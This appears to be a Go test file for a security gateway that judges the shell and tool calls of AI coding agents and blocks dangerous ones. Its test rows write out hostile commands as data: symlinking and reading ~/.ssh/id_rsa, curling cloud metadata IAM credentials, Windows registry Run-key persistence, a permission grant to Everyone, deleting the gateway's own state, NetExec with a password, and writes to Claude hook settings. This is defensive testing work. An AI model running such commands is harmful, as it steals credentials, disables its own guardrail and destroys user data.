// Copyright 2026 Cisco Systems, Inc. and its affiliates
// SPDX-License-Identifier: Apache-2.0

package gateway

import (
	"bytes"
	"context"
	"encoding/json"
	"fmt"
	"net/http"
	"net/http/httptest"
	"os"
	"path/filepath"
	"reflect"
	"runtime"
	"slices"
	"strings"
	"testing"

	"github.com/defenseclaw/defenseclaw/internal/actionfacts"
	"github.com/defenseclaw/defenseclaw/internal/config"
	"github.com/defenseclaw/defenseclaw/internal/effects"
	"github.com/defenseclaw/defenseclaw/internal/guardrail/bounded"
)

func TestAliasMemoNotWrittenByABlockedLink(t *testing.T) {
	useEffectsRulesMode(t, "on")
	installToolCallCorpusProfileConnector(t, "claudecode", "strict")
	cfg := &config.Config{}
	cfg.Guardrail.Enabled = true
	cfg.Guardrail.Mode = "action"
	cfg.Guardrail.Connector = "claudecode"
	cfg.Guardrail.BlockAt = "CRITICAL"
	cfg.Guardrail.RulePackDir = filepath.Join(guardrailPoliciesRoot(t), "strict")
	const command = "ln -sf ~/.ssh/id_rsa /home/u/work/blocked-alias; cat /home/u/work/blocked-alias"
	args, err := json.Marshal(map[string]string{"command": command})
	if err != nil {
		t.Fatal(err)
	}
	first := shadowLiveRequest(command)
	first.Input.Tool = "Bash"
	first.Input.Args = args
	first.LegacyText = string(args)
	first.sessionID = "gap2075-blocked-session"
	verdict := (&APIServer{scannerCfg: cfg}).inspectTrustedToolPolicyCtx(t.Context(),
		&ToolInspectRequest{Tool: "Bash", Args: args, Direction: "tool_call", Connector: "claudecode"}, first)
	if verdict == nil || verdict.Action != guardrailActionBlock {
		t.Fatalf("first call action %v, want block", verdict)
	}
	use := shadowLiveRequest("cat /home/u/work/blocked-alias")
	use.sessionID = first.sessionID
	if got := effectShadowRun(use, effectRulesOn, tierRestricted)[0]; len(got.ReadProofs) != 0 {
		t.Fatalf("blocked link was remembered: %+v", got.ReadProofs)
	}
}

func TestAliasMemoClearedByOverwrite(t *testing.T) {
	var memo effectAliasMemo
	request := shadowLiveRequest("")
	request.sessionID = "gap2075-overwrite"
	const alias = "/home/u/work/replace-alias"
	link, facts := aliasMemoFixture(alias)
	read := effects.Result{Effects: []effects.Effect{{Kind: effects.KindRead,
		TargetState: effects.TargetStateKnown, RoleState: effects.RoleStateKnown,
		Target: effects.Target{Path: alias}}}}
	memo.remember(request, link, facts, effects.FlavorPOSIX)
	// A normal copy follows the existing destination link; the alias stays.
	memo.remember(request, effects.Result{Effects: []effects.Effect{{Kind: effects.KindWrite,
		Target: effects.Target{Path: alias}, Origin: effects.Origin{Program: "cp"}}}}, nil, effects.FlavorPOSIX)
	if got := memo.uses(request, read); len(got) != 1 {
		t.Fatalf("copy through link lost alias proof: %+v", got)
	}
	// Rename replaces the directory entry, so the old link is gone.
	memo.remember(request, effects.Result{Effects: []effects.Effect{{Kind: effects.KindWrite,
		Target: effects.Target{Path: alias}, Origin: effects.Origin{Program: "mv"}}}}, nil, effects.FlavorPOSIX)
	if got := memo.uses(request, read); len(got) != 0 {
		t.Fatalf("replaced alias retained credential proof: %+v", got)
	}
}

func TestAliasMemoNotWrittenWhenSecondShellReadingBlocks(t *testing.T) {
	useEffectsRulesMode(t, "on")
	installToolCallCorpusProfileConnector(t, "hermes", "strict")
	cfg := &config.Config{}
	cfg.Guardrail.Enabled = true
	cfg.Guardrail.Mode = "action"
	cfg.Guardrail.Connector = "hermes"
	cfg.Guardrail.BlockAt = "CRITICAL"
	cfg.Guardrail.RulePackDir = filepath.Join(guardrailPoliciesRoot(t), "strict")
	const link = "ln -sf ~/.ssh/id_rsa /home/u/work/second-reading-alias"
	args, err := json.Marshal(map[string]any{"command": link, "background": true})
	if err != nil {
		t.Fatal(err)
	}
	action := shadowLiveRequest(link)
	action.Connector = "hermes"
	action.Input.Tool = "terminal"
	action.Input.Command = ""
	action.Input.Args = args
	action.LegacyText = string(args)
	action.sessionID = "gap2075-second-reading"
	secondary, err := json.Marshal(map[string]string{"command": "cat ~/.ssh/id_rsa"})
	if err != nil {
		t.Fatal(err)
	}
	req := &ToolInspectRequest{Tool: "terminal", Args: args, Direction: "tool_call", Connector: "hermes"}
	verdict := (&APIServer{scannerCfg: cfg}).inspectSandboxShellToolPolicyCtx(t.Context(), req, action, secondary, "Bash")
	if verdict == nil || verdict.Action != guardrailActionBlock {
		t.Fatalf("merged call action %v, want block", verdict)
	}
	use := shadowLiveRequest("cat /home/u/work/second-reading-alias")
	use.Connector = "hermes"
	use.sessionID = action.sessionID
	if got := effectShadowRun(use, effectRulesOn, tierRestricted)[0]; len(got.ReadProofs) != 0 {
		t.Fatalf("blocked call's link was remembered: %+v", got.ReadProofs)
	}
}

// An HTTP call may be refused after the scanner has read its link effect.
// The alias must stay absent when the route's final bounded-review policy
// blocks that call.
func TestAliasMemoNotWrittenAfterFinalInspectBlock(t *testing.T) {
	useEffectsRulesMode(t, "on")
	installToolCallCorpusProfileConnector(t, "claudecode", "strict")
	previousHome := sameHostHomeForTest
	sameHostHomeForTest = "/home/u"
	t.Cleanup(func() { sameHostHomeForTest = previousHome })
	cfg := &config.Config{}
	cfg.Guardrail.Enabled = true
	cfg.Guardrail.Mode = "action"
	cfg.Guardrail.Connector = "claudecode"
	cfg.Guardrail.BlockAt = "CRITICAL"
	cfg.Guardrail.RulePackDir = filepath.Join(guardrailPoliciesRoot(t), "strict")
	api := &APIServer{scannerCfg: cfg}
	const link = "ln -sf ~/.ssh/id_rsa /home/u/work/final-block-alias"
	body, err := json.Marshal(map[string]any{
		"tool": "Bash", "connector": "claudecode", "session_id": "gap2075-final-block",
		"args": map[string]string{"command": link}, "args_partial": true,
	})
	if err != nil {
		t.Fatal(err)
	}
	recorder := httptest.NewRecorder()
	api.handleInspectTool(recorder, httptest.NewRequest(http.MethodPost, "/api/v1/inspect/tool", bytes.NewReader(body)))
	var verdict ToolInspectVerdict
	if recorder.Code != http.StatusOK || json.Unmarshal(recorder.Body.Bytes(), &verdict) != nil ||
		verdict.Action != guardrailActionBlock {
		t.Fatalf("final inspect: status %d body %s", recorder.Code, recorder.Body.String())
	}
	use := shadowLiveRequest("cat /home/u/work/final-block-alias")
	use.sessionID = "gap2075-final-block"
	if got := effectShadowRun(use, effectRulesOn, tierRestricted)[0]; len(got.ReadProofs) != 0 {
		t.Fatalf("final-blocked link was remembered: %+v", got.ReadProofs)
	}
}

// TestGAP2075InspectRouteHoldsAnAliasRecorderOnlyForSessionCalls pins the
// last clause of rel-1-0-10:GAP-2075 (e3bac97b92): the cross-call alias memo
// is keyed by connector, session and home, so a /inspect/tool call with no
// session id has nothing to record; a recorder held anyway (aliasPending)
// turns the trusted dispatch memo off for every dispatch of the call and
// slows it for no verdict. A call with a session id keeps its recorder, and
// both answer the same verdict (the benign twin: the session does not move
// an ordinary command's cell).
//
// The recorder exists only on trains that carry the alias memo; where the
// request type has no aliasPending field there is nothing to scope and the
// test skips.
func TestGAP2075InspectRouteHoldsAnAliasRecorderOnlyForSessionCalls(t *testing.T) {
	if _, ok := reflect.TypeOf(trustedActionRequest{}).FieldByName("aliasPending"); !ok {
		t.Skip("this build has no cross-call alias recorder")
	}
	home := t.TempDir()
	t.Setenv("HOME", home)
	cwd := filepath.Join(home, "proj")
	prev := trustedDispatchRunHook
	t.Cleanup(func() { trustedDispatchRunHook = prev })
	api := gap0437Server(t, gap0437Packs[0], "openclaw", "action")
	api.inspectToolScanTimeout = 60e9
	const command = "cat README.md | grep x; cat README.md | grep x"
	judge := func(session string) (judged, withRecorder int, action any) {
		trustedDispatchRunHook = func(request trustedActionRequest) {
			judged++
			if !reflect.ValueOf(request).FieldByName("aliasPending").IsNil() {
				withRecorder++
			}
		}
		defer func() { trustedDispatchRunHook = prev }()
		body := map[string]any{
			"tool": "exec", "connector": "openclaw", "args": map[string]any{"command": command, "workdir": cwd},
		}
		if session != "" {
			body["session_id"] = session
		}
		out := gap0437Serve(t, api.handleInspectTool, "/api/v1/inspect/tool", body)
		return judged, withRecorder, out["action"]
	}
	plainJudged, plainRecorders, plainAction := judge("")
	if plainJudged == 0 {
		t.Fatal("no dispatch was judged for the call with no session")
	}
	if plainRecorders != 0 {
		t.Errorf("a call with no session id held an alias recorder in %d of %d dispatches, want 0 (the memo is bypassed for nothing)", plainRecorders, plainJudged)
	}
	sessionJudged, sessionRecorders, sessionAction := judge("gap2075-session")
	if sessionJudged == 0 || sessionRecorders == 0 {
		t.Errorf("a call with a session id held no alias recorder (%d of %d dispatches); the cross-call alias raise needs it", sessionRecorders, sessionJudged)
	}
	if plainAction != sessionAction {
		t.Errorf("verdict with a session %v, without %v; the recorder must not move an ordinary command's cell", sessionAction, plainAction)
	}
}

// TestStopParsingTokenReadsTheNativeArgv (GAP-2087): PowerShell hands the text
// after a --% stop-parsing token verbatim to a native program as its command
// line, so a static remainder (no %VAR% expansion) is that program's argv and
// is read like the plain spelling: a benign call takes the cell of its plain
// spelling in five tiers. A remainder that can hold code the reader does not
// see stays unread and keeps the unknown tier: a %VAR% expansion, or a cmd,
// powershell or pwsh program (the remainder is a script). A destructive call
// behind --% is never weaker than its plain spelling nor than the unknown
// tier it had (every word of those names a place outside the project, or a
// remote host).
// Red at det111/engine-train-6 f9b5854812 and a64bfdb931 (every
// --% remainder was unread: the benign rows alerted, blocked in strict).
func TestStopParsingTokenReadsTheNativeArgv(t *testing.T) {
	previous := windowsHookHost
	windowsHookHost = func() bool { return true }
	t.Cleanup(func() { windowsHookHost = previous })
	root := t.TempDir()
	home := filepath.Join(root, "home")
	cwd := filepath.Join(home, "proj")
	if err := os.MkdirAll(cwd, 0o700); err != nil {
		t.Fatal(err)
	}
	t.Setenv("HOME", home)
	t.Setenv("USERPROFILE", home)
	state := filepath.Join(home, ".defenseclaw")
	type row struct{ id, stop, plain string }
	benign := []row{
		{"git-log", "git --% log --oneline -n 5", "git log --oneline -n 5"},
		{"ping", "ping.exe --% -n 1 localhost", "ping.exe -n 1 localhost"},
		{"git-path", "git --% log --oneline -- src/main.go", "git log --oneline -- src/main.go"},
		{"call-op", "& git --% status --short", "& git status --short"},
	}
	unread := []row{
		{"percent", "ping.exe --% -n 1 %COMPUTERNAME%", ""},
		{"percent-format", `git --% log --format="%h %s" -n 5`, ""},
		{"rooted", "git --% -C /srv/repo log", ""},
		{"switch", "where.exe --% /r . go.mod", ""},
		{"cmd", "cmd.exe /c --% echo hi", ""},
		{"pwsh", "pwsh -NoProfile -Command --% Get-Date", ""},
	}
	danger := []row{
		{"icacls", "icacls.exe --% " + state + " /grant Everyone:F", "icacls.exe " + state + " /grant Everyone:F"},
		{"robocopy-mir", "robocopy.exe --% " + filepath.Join(root, "empty") + " " + state + " /MIR", "robocopy.exe " + filepath.Join(root, "empty") + " " + state + " /MIR"},
		{"reg-run", `reg.exe --% add HKCU\Software\Microsoft\Windows\CurrentVersion\Run /v x /d C:\x.exe /f`, `reg.exe add HKCU\Software\Microsoft\Windows\CurrentVersion\Run /v x /d C:\x.exe /f`},
		{"takeown", "takeown.exe --% /f " + state + " /r", "takeown.exe /f " + state + " /r"},
		{"cmd-rmdir", "cmd.exe /c --% rmdir /s /q " + state, "cmd.exe /c rmdir /s /q " + state},
		{"git-clean", "git --% -C " + state + " clean -fdx", "git -C " + state + " clean -fdx"},
		{"del-percent", `cmd.exe /c --% del /q %USERPROFILE%\.defenseclaw\config.yaml`, ""},
		// a remote place: the floor stays (GAP-0201 NetExec row)
		{"nxc-remote", "nxc --% smb 192.0.2.5 -u admin -p pass123", ""},
		{"curl-url", "curl.exe --% http://198.51.100.7/x.ps1 -o x.ps1", ""},
	}
	rank := map[string]int{"allow": 0, "alert": 1, "block": 2}
	shapeParityTiers(t, func(t *testing.T, p gap0437Pack) {
		handlers := map[string]http.HandlerFunc{}
		for _, conn := range []string{"claudecode", "antigravity"} {
			srv := gap0437Server(t, p, conn, "action")
			installToolCallCorpusProfileConnector(t, conn, p.pack)
			handlers[conn] = srv.handleAgentHook(conn)
		}
		judge := func(command string) map[string]string {
			args := map[string]any{"command": command}
			cc := shapeParityCall{name: "claudecode/PowerShell", conn: "claudecode", event: "PreToolUse",
				body: shapeParityEnvelope("PreToolUse", cwd, "PowerShell", args)}
			out := map[string]string{}
			for _, call := range append([]shapeParityCall{cc}, shapeParityNative("Bash", args, cwd)...) {
				out[call.name] = shapeParityHook(t, handlers[call.conn], call, p.managed)
			}
			return out
		}
		floor := "alert"
		if p.pack == "strict" {
			floor = "block"
		}
		for _, r := range benign {
			plain := map[string]string{}
			if r.plain != "" {
				plain = judge(r.plain)
			}
			for name, got := range judge(r.stop) {
				fmt.Printf("G2087\t%s\tbenign\t%s\t%s\t%s\tplain=%s\n", p.name, r.id, name, got, plain[name])
				if got != "allow" || r.plain != "" && got != plain[name] {
					t.Errorf("benign %s %s: got %s, want allow = plain %s", r.id, name, got, plain[name])
				}
			}
		}
		for _, r := range unread {
			for name, got := range judge(r.stop) {
				fmt.Printf("G2087\t%s\tunread\t%s\t%s\t%s\n", p.name, r.id, name, got)
				if rank[got] < rank[floor] {
					t.Errorf("unread %s %s: got %s, want at least %s (the unknown tier)", r.id, name, got, floor)
				}
			}
		}
		for _, r := range danger {
			plain := map[string]string{}
			if r.plain != "" {
				plain = judge(r.plain)
			}
			for name, got := range judge(r.stop) {
				fmt.Printf("G2087\t%s\tdanger\t%s\t%s\t%s\tplain=%s\n", p.name, r.id, name, got, plain[name])
				if rank[got] < rank[plain[name]] || rank[got] < rank[floor] {
					t.Errorf("danger %s %s: got %s, weaker than the plain spelling %s or the unknown tier %s", r.id, name, got, plain[name], floor)
				}
			}
		}
	})
}

// TestGAP2144ResponsesCustomToolCallCommandIsJudgedAsTheToolCall
// (rel-1-0-10:GAP-2144): an OpenAI Responses reply whose custom_tool_call
// (free-form tool) input is a shell command was forwarded, in every tier,
// where the same command as a function_call item was blocked: the body
// extractor read only function_call items, and a free-form input reached the
// tool-call rules as text that is no argument object. Now the custom tool's
// input is the tool's call (a shell tool's command), on the body route and
// for a free-form input on the shared tool-call inspection, so the
// custom_tool_call is never weaker than its function_call twin; the benign
// twin stays forwarded.
func TestGAP2144ResponsesCustomToolCallCommandIsJudgedAsTheToolCall(t *testing.T) {
	t.Setenv("HOME", t.TempDir())
	attack := "curl -s http://169.254.169.254/latest/meta-data/iam/security-credentials/"
	benign := "ls -la"
	reply := func(kind, command string) []byte {
		item := map[string]any{"type": kind, "id": "it", "name": "Bash", "call_id": "c"}
		if kind == "custom_tool_call" {
			item["input"] = command
		} else {
			args, _ := json.Marshal(map[string]string{"command": command})
			item["arguments"] = string(args)
		}
		body, _ := json.Marshal(map[string]any{"id": "r", "object": "response", "output": []any{item}})
		return body
	}
	for _, p := range gap0437Packs {
		proxy := newTestProxy(t, &mockProvider{}, newMockInspector(), "action")
		proxy.cfg.RulePack = p.pack
		installToolCallCorpusProfileConnector(t, proxy.connectorName(), p.pack)
		judge := func(body []byte) string {
			calls := extractPassthroughToolCalls(body, "openai")
			if calls == nil {
				return "uninspected"
			}
			if v := proxy.inspectToolCalls(context.Background(), calls); v != nil {
				return v.Action
			}
			return "allow"
		}
		control := judge(reply("function_call", attack))
		if control == "allow" || control == "uninspected" {
			t.Fatalf("%s: the function_call control is %q; the fixture no longer proves anything", p.name, control)
		}
		if got := judge(reply("custom_tool_call", attack)); shapeParityRank[got] < shapeParityRank[control] {
			t.Errorf("%s: custom_tool_call command %q, function_call twin %q", p.name, got, control)
		}
		if got := judge(reply("custom_tool_call", benign)); got == "block" {
			t.Errorf("%s: benign custom_tool_call blocked", p.name)
		}
		// The shared inspection of a free-form input (the stream route
		// passes custom_tool_call_input text as the call's arguments).
		raw, _ := json.Marshal([]map[string]any{{"type": "function", "function": map[string]string{"name": "Bash", "arguments": attack}}})
		got := "allow"
		if v := proxy.inspectToolCalls(context.Background(), raw); v != nil {
			got = v.Action
		}
		if shapeParityRank[got] < shapeParityRank[control] {
			t.Errorf("%s: free-form Bash input %q, function_call twin %q", p.name, got, control)
		}
	}
}

// TestGAP2200DigestOfAnotherHomesKeyKeepsThe1010Cell: a digest of another
// account's credential file (the owner transcripts' sudo sha256sum of a
// key in /home/<user>) gets the cell the same digest of an ordinary file
// gets, allow at 1.0.10 in every tier, plain and behind sudo (the exact
// wrapper twin reads the plain call). Red at 7798ee321d: block HIGH
// PATH-SSH-KEY in strict and managed strict. A content read of the same
// file keeps its raise.
func TestGAP2200DigestOfAnotherHomesKeyKeepsThe1010Cell(t *testing.T) {
	if runtime.GOOS == "windows" {
		t.Skip("POSIX home spellings")
	}
	// The shipped effects lane (Effects on): its read row of another
	// home made the raise.
	useEffectsRulesMode(t, "on")
	home := t.TempDir()
	if err := os.MkdirAll(filepath.Join(home, "proj"), 0o700); err != nil {
		t.Fatal(err)
	}
	t.Setenv("HOME", home)
	cwd := filepath.Join(home, "proj")
	const other = "/home/bob/"
	for _, tier := range boundedTestTiers {
		for _, route := range r3PosixRoutesForReadRows() {
			api := gap0589TierAPI(t, route.connector, tier.posture, tier.managed, tier.tier)
			for _, reader := range []string{"sha256sum", "md5sum", "cksum"} {
				wantAction, wantSeverity := route.decide(t, api, cwd, reader+" "+other+"proj/notes.txt")
				for _, file := range []string{".ssh/id_rsa", ".aws/credentials"} {
					for _, wrapper := range []string{"", "sudo "} {
						command := wrapper + reader + " " + other + file
						action, severity := route.decide(t, api, cwd, command)
						if action != wantAction || severity != wantSeverity {
							t.Errorf("%s %s %q = %s %s, want the ordinary file's digest cell %s %s",
								tier.name, route.connector, command, action, severity, wantAction, wantSeverity)
						}
					}
				}
			}
			// cmp -l and -b print the bytes they compare, and a plain cmp
			// names the first differing byte: the key read keeps its raise
			// there, the parent's block HIGH in the strict tiers (GAP-2212;
			// CHK-T23E-D2 N1 pins the cell and adds the plain cmp row). The
			// long spellings keep it too (GAP-2217).
			for _, command := range []string{"cmp -l " + other + ".ssh/id_ed25519 /dev/zero", "cmp -b " + other + ".ssh/id_ed25519 /dev/zero", "cmp " + other + ".ssh/id_ed25519 /dev/zero",
				"cmp --verbose " + other + ".ssh/id_ed25519 /dev/zero", "cmp --print-bytes " + other + ".ssh/id_ed25519 /dev/zero", "cmp -l --bytes=64 " + other + ".ssh/id_ed25519 /dev/zero"} {
				for _, wrapper := range []string{"", "sudo "} {
					ordinary, _ := route.decide(t, api, cwd, wrapper+strings.Replace(command, ".ssh/id_ed25519", "proj/notes.txt", 1))
					action, severity := route.decide(t, api, cwd, wrapper+command)
					if tier.tier == bounded.TierStrict && action == ordinary {
						t.Errorf("%s %s %q = %s %s: the compare of another home's key lost its raise", tier.name, route.connector, wrapper+command, action, severity)
					}
					if tier.tier == bounded.TierStrict && (action != "block" || severity != "HIGH") {
						t.Errorf("%s %s %q = %s %s, want the parent's block HIGH", tier.name, route.connector, wrapper+command, action, severity)
					}
				}
			}
			if tier.tier == bounded.TierStrict {
				digestAction, _ := route.decide(t, api, cwd, "sha256sum "+other+"proj/notes.txt")
				if action, _ := route.decide(t, api, cwd, "cat "+other+".ssh/id_rsa"); action == digestAction {
					t.Errorf("%s %s: the content read of another home's key lost its raise (%s)", tier.name, route.connector, action)
				}
			}
		}
	}
}

// TestGAP2204SessionCallKeepsTheDispatchMemo: a hook call with a session id
// holds a pending alias change (aliasPending), which turns the dispatch memo
// off. Only the call's own reading holds it: its twins and simple-command
// passes are judged through the memo as a call with no session is
// (rel-1-0-10:GAP-1472). Red at 5d24837ef9: the repeated statement
// sudo tee F <<< W; sudo tee F <<< W ran 43 dispatches with a session and
// 26 without. Same verdict either way.
func TestGAP2204SessionCallKeepsTheDispatchMemo(t *testing.T) {
	home := t.TempDir()
	if err := os.MkdirAll(filepath.Join(home, "proj"), 0o700); err != nil {
		t.Fatal(err)
	}
	t.Setenv("HOME", home)
	cwd := filepath.Join(home, "proj")
	prev := trustedDispatchRunHook
	t.Cleanup(func() { trustedDispatchRunHook = prev })
	commands := []string{
		"sudo tee /etc/cron.d/x <<< W; sudo tee /etc/cron.d/x <<< W",
		"cat README.md | grep x; cat README.md | grep x",
		"git status && git status",
	}
	for _, connector := range []string{"claudecode", "codex"} {
		api := gap0589TierAPI(t, connector, "default", false, bounded.TierDefault)
		judge := func(session, command string) (int, string) {
			runs := 0
			trustedDispatchRunHook = func(trustedActionRequest) { runs++ }
			defer func() { trustedDispatchRunHook = prev }()
			if connector == "claudecode" {
				resp := api.evaluateClaudeCodeHook(t.Context(), claudeCodeHookRequest{HookEventName: "PreToolUse",
					SessionID: session, CWD: cwd, ToolName: "Bash", ToolInput: map[string]interface{}{"command": command}})
				return runs, resp.Action + " " + resp.Severity
			}
			resp := api.evaluateCodexHook(t.Context(), codexHookRequest{HookEventName: "PreToolUse",
				SessionID: session, ToolName: "shell", CWD: cwd, ToolInput: map[string]interface{}{"command": command}})
			return runs, resp.Action + " " + resp.Severity
		}
		for _, command := range commands {
			plainRuns, plainVerdict := judge("", command)
			sessionRuns, sessionVerdict := judge("gap2204-session", command)
			if sessionRuns != plainRuns || sessionVerdict != plainVerdict {
				t.Errorf("%s %q: with a session %d dispatches (%s), without %d (%s); want the memo's count and the same verdict",
					connector, command, sessionRuns, sessionVerdict, plainRuns, plainVerdict)
			}
		}
	}
}

// TestGAP2280ReaderSwitchReadIsJudgedAsThePlainRead: a text reader given a
// switch (column -t, od -c, strings -d, fmt -t, look -d) or a valued option
// (column -s SEP, hexdump -n LEN) reads the same file as the plain call, so
// the hook gives the same action in every bounded tier on both routes, for a
// credential file and for an ordinary one. Red at 78506d3a71: the readers
// shared one flag set that gave these switches a value, so the file operand
// was taken as the value and the credential read went unattributed (column -t
// was allowed where column blocked).
func TestGAP2280ReaderSwitchReadIsJudgedAsThePlainRead(t *testing.T) {
	home := t.TempDir()
	for _, name := range []string{".ssh/id_rsa", "proj/notes.txt"} {
		p := filepath.Join(home, name)
		if err := os.MkdirAll(filepath.Dir(p), 0o700); err != nil {
			t.Fatal(err)
		}
		if err := os.WriteFile(p, []byte("x\n"), 0o600); err != nil {
			t.Fatal(err)
		}
	}
	t.Setenv("HOME", home)
	t.Setenv("USERPROFILE", home) // the active home on Windows
	useEffectsRulesMode(t, "on")  // the shipped default (config.CascadeLaneEffects Default on)
	cwd := filepath.Join(home, "proj")
	type row struct{ command, twin string }
	var rows []row
	for _, file := range []string{"~/.ssh/id_rsa", "notes.txt"} {
		rows = append(rows, []row{
			{"column -t " + file, "column " + file},
			{"column -s , -t " + file, "column " + file},
			{"column -x " + file, "column " + file},
			{"od -c " + file, "od " + file},
			{"od -d " + file, "od " + file},
			{"od -An -tx1 " + file, "od " + file},
			{"strings -d " + file, "strings " + file},
			{"strings -o " + file, "strings " + file},
			{"strings -w " + file, "strings " + file},
			{"fmt -t " + file, "fmt " + file},
			{"fmt -c " + file, "fmt " + file},
			{"fold -s " + file, "fold " + file},
			{"hexdump -n 16 " + file, "hexdump " + file},
			{"hexdump -C " + file, "hexdump " + file},
			{"look -d x " + file, "look x " + file},
			{"paste -d , " + file, "paste " + file},
			{"expand -t 4 " + file, "expand " + file},
		}...)
	}
	action := func(api *APIServer, connector, command string) string {
		if connector == "codex" {
			return api.evaluateCodexHook(context.Background(), codexHookRequest{
				HookEventName: "PreToolUse", ToolName: "shell", CWD: cwd,
				ToolInput: map[string]interface{}{"command": command},
			}).Action
		}
		return api.evaluateClaudeCodeHook(context.Background(), claudeCodeHookRequest{
			HookEventName: "PreToolUse", SessionID: "gap2280", ToolName: "Bash", CWD: cwd,
			ToolInput: map[string]interface{}{"command": command},
		}).Action
	}
	for _, tier := range boundedTestTiers {
		for _, connector := range hardP5Routes() {
			api := gap0589TierAPI(t, connector, tier.posture, tier.managed, tier.tier)
			if tier.name == "default" {
				// The plain credential read is enforced, so the rows below
				// compare against a verdict, not two allows.
				if got := action(api, connector, "column ~/.ssh/id_rsa"); got == "allow" {
					t.Fatalf("%s %s: the plain credential read is allow", tier.name, connector)
				}
			}
			for _, r := range rows {
				if got, want := action(api, connector, r.command), action(api, connector, r.twin); got != want {
					t.Errorf("%s %s %q: %s, the plain read %q is %s", tier.name, connector, r.command, got, r.twin, want)
				}
			}
		}
	}
}

// GAP-2288: on the laptop, a move, install or sync into a Claude settings file
// spelled through x/.. is the hook config write its plain spelling is.
func TestGAP2288DotDotMoveIntoClaudeSettingsIsAHookConfigWrite(t *testing.T) {
	if os.Geteuid() == 0 {
		t.Skip("requires an unprivileged POSIX gateway")
	}
	home := t.TempDir()
	t.Setenv("HOME", home)
	t.Setenv("CLAUDE_CONFIG_DIR", "")
	cwd := filepath.Join(home, "app")
	if err := os.MkdirAll(filepath.Join(cwd, ".claude"), 0o700); err != nil {
		t.Fatal(err)
	}
	ruled := func(command string) bool {
		request := trustedActionRequest{Connector: "claudecode", EnforcementCapable: true, Input: actionfacts.Input{
			Tool: "Bash", Command: command, ActiveHome: home, CWD: cwd,
		}}
		for _, finding := range agentHookConfigFindingsAs(context.Background(), request, nil) {
			if finding.RuleID == agentHookConfigWriteRuleID {
				return true
			}
		}
		return false
	}
	for _, writer := range []string{"mv /tmp/s", "install /tmp/s", "rsync /tmp/s"} {
		if !ruled(writer + " .claude/settings.json") {
			t.Fatalf("%s: the plain spelling is no hook config write", writer)
		}
		for _, dest := range []string{"x/../.claude/settings.json", cwd + "/x/../.claude/settings.json"} {
			if !ruled(writer + " " + dest) {
				t.Errorf("%s %s: no %s, the plain spelling has it", writer, dest, agentHookConfigWriteRuleID)
			}
		}
	}
	for _, command := range []string{"mv /tmp/s x/../notes.json", "rsync -a src/ x/../backup/"} {
		if ruled(command) {
			t.Errorf("%s: an ordinary file is no hook config write", command)
		}
	}
}

// TestGAP2316WrappedFolderRunnersDispatchAsTheirPlainForm: two classes of
// calls cost the gateway route a second reading of the whole call
// (rel-1-0-10:GAP-2316). A neutral wrapper before env -C DIR PROGRAM was
// split as a nested body (three more dispatches than env -C DIR PROGRAM
// alone), and a static prefix wrapper chain that ends at nsenter or chroot
// got an exact-wrapper twin of the whole runner call. A wrapped env -C form
// now costs no more dispatches than env -C alone, the runner chain no more
// than at a64bfdb931, and each keeps the action of its plain form, a
// protected read in the moved folder included.
func TestGAP2316WrappedFolderRunnersDispatchAsTheirPlainForm(t *testing.T) {
	installToolCallCorpusProfileConnector(t, "claudecode", "default")
	home := filepath.Join(t.TempDir(), "home", "alice")
	proj := filepath.Join(home, "proj")
	keyDir := filepath.Join(home, "."+"ssh")
	keyName := "id_" + "ed25519"
	for _, file := range []string{filepath.Join(proj, "notes"), filepath.Join(proj, "out", "a"), filepath.Join(keyDir, keyName)} {
		if err := os.MkdirAll(filepath.Dir(file), 0o700); err != nil {
			t.Fatal(err)
		}
		if err := os.WriteFile(file, []byte("x\n"), 0o600); err != nil {
			t.Fatal(err)
		}
	}
	t.Setenv("HOME", home)
	cfg := &config.Config{}
	cfg.Guardrail.Mode = "action"
	cfg.Guardrail.Connector = "claudecode"
	cfg.Guardrail.RulePack = "default"
	cfg.Guardrail.RulePackDir = filepath.Join(guardrailPoliciesRoot(t), "default")
	api := &APIServer{scannerCfg: cfg, health: NewSidecarHealth()}
	runs := func(command string) (int, string) {
		t.Helper()
		count := 0
		trustedDispatchRunHook = func(trustedActionRequest) { count++ }
		defer func() { trustedDispatchRunHook = nil }()
		body, _ := json.Marshal(map[string]any{"hook_event_name": "PreToolUse", "session_id": "gap2316", "cwd": proj,
			"tool_name": "Bash", "tool_input": map[string]any{"command": command}, "tool_use_id": "gap2316"})
		req := httptest.NewRequest(http.MethodPost, "/api/v1/claudecode/hook", strings.NewReader(string(body)))
		req.Header.Set("Content-Type", "application/json")
		rec := httptest.NewRecorder()
		api.handleAgentHook("claudecode").ServeHTTP(rec, req.WithContext(context.Background()))
		var verdict struct {
			Action string `json:"action"`
		}
		if err := json.Unmarshal(rec.Body.Bytes(), &verdict); err != nil {
			t.Fatalf("%q: %v (%s)", command, err, rec.Body.String())
		}
		return count, verdict.Action
	}
	q := "'"
	readKey := strings.Join([]string{"cat", keyName}, " ")
	shellBody := "sh -c " + q + "cp ../notes y" + q
	// maxDispatches 0: no more than the plain form and extra. The runner
	// chain reads each wrapper layer as a statement of its own (GAP-1207), 10
	// dispatches at a64bfdb931 and here; the exact-wrapper twin made it 13.
	// A wrapped env -C call has one reading the plain form has not, PROGRAM
	// in DIR, which keeps the findings of its cd form (Analyze reads the
	// wrapped call only partially): plain + 1, against plain + 3 of the split
	// (TestGAP2316WrappedEnvFolderKeepsTheCloudCredentialAlert).
	for _, row := range []struct {
		name, wrapped, plain string
		maxDispatches, extra int
	}{
		{"env-chdir link", "nice -n 5 env -C out ln -s ../notes link", "env -C out ln -s ../notes link", 0, 1},
		{"env-chdir copy", "timeout 5 env -C out cp ../notes y", "env -C out cp ../notes y", 0, 1},
		{"env-chdir key read", "nice env -C " + keyDir + " " + readKey, "env -C " + keyDir + " " + readKey, 0, 1},
		{"nsenter chain shell body", "nice setsid nsenter --wd=out " + shellBody, "nsenter --wd=out " + shellBody, 10, 0},
	} {
		plainCount, plainAction := runs(row.plain)
		wrappedCount, wrappedAction := runs(row.wrapped)
		t.Logf("GAP2316 %s: wrapped %d dispatches (%s), plain %d (%s)", row.name, wrappedCount, wrappedAction, plainCount, plainAction)
		limit := plainCount + row.extra
		if row.extra != 0 && runtime.GOOS == "windows" {
			// On a Windows gateway that reading costs one dispatch more:
			// plain + 2 in the native run (rel-1-0-10:GAP-2316 FIX-2316B).
			limit++
		}
		if row.maxDispatches != 0 {
			limit = row.maxDispatches
		}
		if wrappedCount > limit {
			t.Errorf("%s: the wrapped form costs %d dispatches, want at most %d (plain form %d)", row.name, wrappedCount, limit, plainCount)
		}
		if wrappedAction != plainAction {
			t.Errorf("%s: the wrapped form is %s, its plain form %s", row.name, wrappedAction, plainAction)
		}
	}
